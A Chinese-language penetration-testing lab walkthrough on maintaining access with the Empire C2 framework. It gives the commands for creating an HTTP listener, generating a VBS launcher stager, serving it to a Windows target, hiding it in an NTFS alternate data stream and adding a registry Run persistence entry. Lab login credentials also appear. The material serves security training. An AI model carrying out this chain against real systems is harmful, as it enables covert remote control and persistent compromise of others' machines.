---
title: "利用 Empire 工具权限维持"
date: 2026-08-07T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试", "权限维持", "C2框架"]
description: "通过使用Empire工具生成payload并用NTFS数据流隐藏文件，最后添加注册表启动项。"
---

## 【实验目的】

通过使用Empire工具生成payload并用NTFS数据流隐藏文件，最后添加注册表启动项。

## 【知识点】

Empire

## 【实验原理】

Empire中文简称“帝国”，是一个针对Windows平台使用PowerShell脚本作为攻击载荷的渗透攻击框架，包括了从stager生成、提权到漏洞维持的一系列功能。Empire实现了无需PowerShell.exe就可以运行PowerShell代理的功能。快速部署后期漏洞利用模块，内置模块有键盘、mimikatz、绕过UAC、内网扫描等等，并且能够适应通信躲避网络检测和大部分安全防护工具的查杀，简单来说有点类似于Metasploit，是一个基于PowerShell的远程控制木马。
Empire类似于Metasploit框架，PowerShell Empire具有一个可以实现粘滞键持久性技术的模块。与Metasploit相比，它支持更多的二进制文件（Narrator，Magnify），不是用CMD替换二进制文件，而是修改调试器注册表项，以便存储将执行stager的PowerShell命令。

NTFS（New Technology File System）是Windows NT内核的系列操作系统支持的、一个特别为网络和磁盘配额、文件加密等管理安全特性设计的磁盘格式，提供长文件名，数据保护和恢复，能通过目录和文件许可实现安全性，并支持跨越分区。

NTFS交换数据流（alternate data streams，简称ADS）是NTFS磁盘格式的一个特性，在NTFS文件系统下，每个文件都可以存在多个数据流，就是说除了主文件流之外还可以有许多非主文件流。它使用资源派生来维持与文件相关的信息，虽然无法看到数据流文件，但是它却是真实存在于我们的系统中的。

## 【软件工具】

- 服务器：Windows Server 2008 1台；防火墙 1台；Kali Linux台；
- 交换机/路由：交换机 2台；路由器 1台；
- 软件：Empire

## 【实验拓扑】

![利用 Empire 工具权限维持：【实验拓扑】 配图 1](/images/security/sec-efc93227313d.webp)

## 【实验预期】

## 【实验步骤】

### 1.生成vbs的木马文件

#### （1）登录攻击机1-kali Linux

单击上方菜单栏中的【环境申请】按钮启动实验拓扑，选择拓扑图中左上方的【攻击机1-kali Linux】，按右键，在弹出的菜单中选择【控制台】，输入用户名密码root/com.1234，登录【攻击机1-kali Linux】界面，如下图所示。

![利用 Empire 工具权限维持：（1）登录攻击机1-kali Linux 配图 2](/images/security/sec-efc93227313d.webp)

#### （2）生成vbs的木马文件

右键桌面，弹出的菜单栏中选择【Open Terminal Here】，打开操作机终端，如下图所示。

![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 3](/images/security/sec-83e370e07888.webp)

进入终端后，输入以下命令并回车，开启Empire服务端，如下图所示。

```
powershell-empire server
```

![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 4](/images/security/sec-8366be238b09.webp)

再次打开一个新的终端窗口，输入以下命令并回车，打开Empire客户端，如下图所示。

```
powershell-empire client
```

![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 5](/images/security/sec-5a57f5bab2af.webp)
![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 6](/images/security/sec-d4094cc96a8d.webp)

输入以下命令并按回车，开启HTTP监听，如下图所示。

```
uselistener http
```

![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 7](/images/security/sec-768a58267e0a.webp)

输入以下命令并按回车，设置监听名称为test，开启本地监听端口8989，最后执行execute命令后，显示【Listener test successfully started】如下图所示。

```
set Name test
set Port 8989
execute
```

![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 8](/images/security/sec-8ea64a034d8f.webp)

输入listener并按回车，查看监听列表，如下图所示。

![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 9](/images/security/sec-b686ee91e54e.webp)

输入以下命令并按回车，进入生成VBS木马生成模块，如下图所示。

```
usestager windows/launcher_vbs
```

![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 10](/images/security/sec-da47eb0aff02.webp)

输入以下命令并按回车，设置绑定监听并生成vbs木马文件，生成路径在`/var/lib/powershell-emprire/empire/client/generated-stagers/launcher.vbs`，如下图所示。

```
set Listener test
execute
```

![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 11](/images/security/sec-0f20a08911d0.webp)

再次打开一个新的终端窗口，输入以下命令并回车，使用cd命令进入`/var/lib/powershell-empire/empire/client/generated-stagers`路径，，如下图所示。

```
cd /var/lib/powershell-empire/empire/client/generated-stagers
```

![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 12](/images/security/sec-8f269d8a034d.webp)

输入以下命令并回车，在Kali攻击机本地开启一个临时的HTTP服务，用于将所生成的木马文件上传至目标服务器本地，如下图所示。

```
python –m SimpleHTTPServer
```

![利用 Empire 工具权限维持：（2）生成vbs的木马文件 配图 13](/images/security/sec-e3c44cc53cd7.webp)

### 2.下载vbs的木马文件

输入以下命令并按回车，使用test用户登录远程服务器，如下图所示。

```
rdesktop -u test -p Admin@123. 202.1.10.34 -g 800x600
```

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 14](/images/security/sec-0a6dd46e3569.webp)

> 注：>注：由第六单元的子任务6.1.1对其添加用户，用户名为【test】，密码为【Admin@123.】。

当显示【Do you trust this certificate （yes/no）?】，输入yes并按回车，弹出目标服务器的远程桌面窗口，等待用户相关配置，至到进入桌面，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 15](/images/security/sec-3cad6eafacac.webp)

弹出远程窗口后，关闭服务器管理器窗口，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 16](/images/security/sec-4891139deb0c.webp)

单击开始菜单按钮，单击选择【Internet Explorer】，打开IE浏览器，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 17](/images/security/sec-635225131b17.webp)

弹出窗口后，单击【稍后询问】按钮，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 18](/images/security/sec-901aaaee2651.webp)

在地址栏输入地址’http://67.220.91.30:8000/’，按下回车，弹出窗口，目标服务器中所使用的IE浏览器会对此网站进行阻拦，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 19](/images/security/sec-55481e0d9948.webp)

依次单击IE浏览器右侧窗口的【工具】→【Internet设置】，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 20](/images/security/sec-2e9bbce4d827.webp)

单击【安全】选项卡，在【选择要查看的区域或更改安全设置。】下方单击【可信站点】→【站点】，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 21](/images/security/sec-e153b3f72842.webp)

弹出窗口后，单击【添加】按钮，最后单击【关闭】按钮，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 22](/images/security/sec-f24817bd205a.webp)

关闭【Internet选项】窗口，如下图所示。![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 23](/images/security/sec-25d049602bca.webp)

刷新网页，发现可正常显示网站内容，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 24](/images/security/sec-fe11f24209b7.webp)

右键【launcher.vbs】链接，弹出菜单后，单击选择【目标另存为（A）…】，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 25](/images/security/sec-adc6ab582fa9.webp)

保存到路径为`C:\Users\test\AppData\Local`路径，单击【保存】按钮，如下图所示。（AppData文件夹是隐藏文件夹，需要关闭隐藏文件）

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 26](/images/security/sec-d5b009209a79.webp)

单击开始菜单按钮，单击选择【命令提示符】，如下图所示。

![利用 Empire 工具权限维持：2.下载vbs的木马文件 配图 27](/images/security/sec-f6851adb1563.webp)

### 3.NTFS数据流隐写文件

弹出命令提示符窗口，输入以下命令并按回车，进入`C:\Users\test\AppData\Local`路径，并使用dir命令列出当前的文件列表，可看到【launcher.vbs】文件在当前路径下，如下图所示。

```
cd C:\Users\test\AppData\Local
dir
```

![利用 Empire 工具权限维持：3.NTFS数据流隐写文件 配图 28](/images/security/sec-127f77e1ec85.webp)

输入以下命令并按回车，将【launcher.vbs】文件以NTFS数据流的方式隐写在【temp】文件夹下，如下图所示。

```
type launcher.vbs>temp:test.vbs
```

![利用 Empire 工具权限维持：3.NTFS数据流隐写文件 配图 29](/images/security/sec-58dd0cad2cb6.webp)

> 注：使用type命令将launcher.vbs以回显的方式写入到temp文件夹中，以C:\Users\test\AppData\Local\temp:test.vbs，这样的形式存在。

使用del命令删除，【launcher.vbs】文件，最后使用dir命令，检测是否删除，如下图所示。

![利用 Empire 工具权限维持：3.NTFS数据流隐写文件 配图 30](/images/security/sec-94965448e70b.webp)

使用wscript命令，执行`C:\Users\test\AppData\Local\temp:test.vbs`vbs文件，如下图所示。

![利用 Empire 工具权限维持：3.NTFS数据流隐写文件 配图 31](/images/security/sec-4a01c7762893.webp)

回到Empire客户端窗口，返回了一个agent，如下图所示。

![利用 Empire 工具权限维持：3.NTFS数据流隐写文件 配图 32](/images/security/sec-b6e77b4720dc.webp)

### 4.添加注册表启动项

执行agents命令查看当前已获取的会话连接，可看到当前【Name】列名称显示【LN4U167M】，如下图所示。

![利用 Empire 工具权限维持：4.添加注册表启动项 配图 33](/images/security/sec-597fc901f4ae.webp)

> 注：【Name】列名称以实际获取的为准。

使用rename命令对当前会话名称进行自定义，如下图所示。

```
rename PYAVW843 demo
```

![利用 Empire 工具权限维持：4.添加注册表启动项 配图 34](/images/security/sec-a2f6bd7187e3.webp)

> 注：【Name】列名称以实际获取的为准。

再次执行agents命令查看当前已获取的会话连接，可看到当前【Name】列名称显示【demo】，如下图所示。

![利用 Empire 工具权限维持：4.添加注册表启动项 配图 35](/images/security/sec-35822850da66.webp)

输入以下命令并按回车，进入该会话，相当于meterpreter中的shell会话，可以执行whoami等相关命令，显示任务在队列中，如下图所示。

```
interact demo
whoami
```

![利用 Empire 工具权限维持：4.添加注册表启动项 配图 36](/images/security/sec-3032bf16c291.webp)

再次使用【interact demo】，显示当前用户【WIN-2008\test】，如下图所示。

![利用 Empire 工具权限维持：4.添加注册表启动项 配图 37](/images/security/sec-efe0d23a0485.webp)

输入以下命令并按回车，使用registry模块进行权限维持进行权限，如下图所示。

```
usemodule powershell/persistence/userland/registry
```

![利用 Empire 工具权限维持：4.添加注册表启动项 配图 38](/images/security/sec-242af062da4c.webp)

输入以下命令并按回车，设置注册表项HKCU:Software\Microsoft\Windows\CurrentVersion\Run进行持久化，运行一个stager或者脚本。输入并执行execute命令，如下图所示。

```
set Listener test
set RegPath HKCU:Software\\Microsoft\\Windows\\CurrentVersion\\Run
execute
```

![利用 Empire 工具权限维持：4.添加注册表启动项 配图 39](/images/security/sec-460de959dcc5.webp)

再次使用【interact demo】，执行任务，成功添加注册表启动项，如下图所示。

![利用 Empire 工具权限维持：4.添加注册表启动项 配图 40](/images/security/sec-ee7b5d94f99f.webp)

## 【实验结论】

通过上述操作，使用Empire工具生成payload并用NTFS数据流隐藏文件，最后添加注册表启动项，符合实验预期。
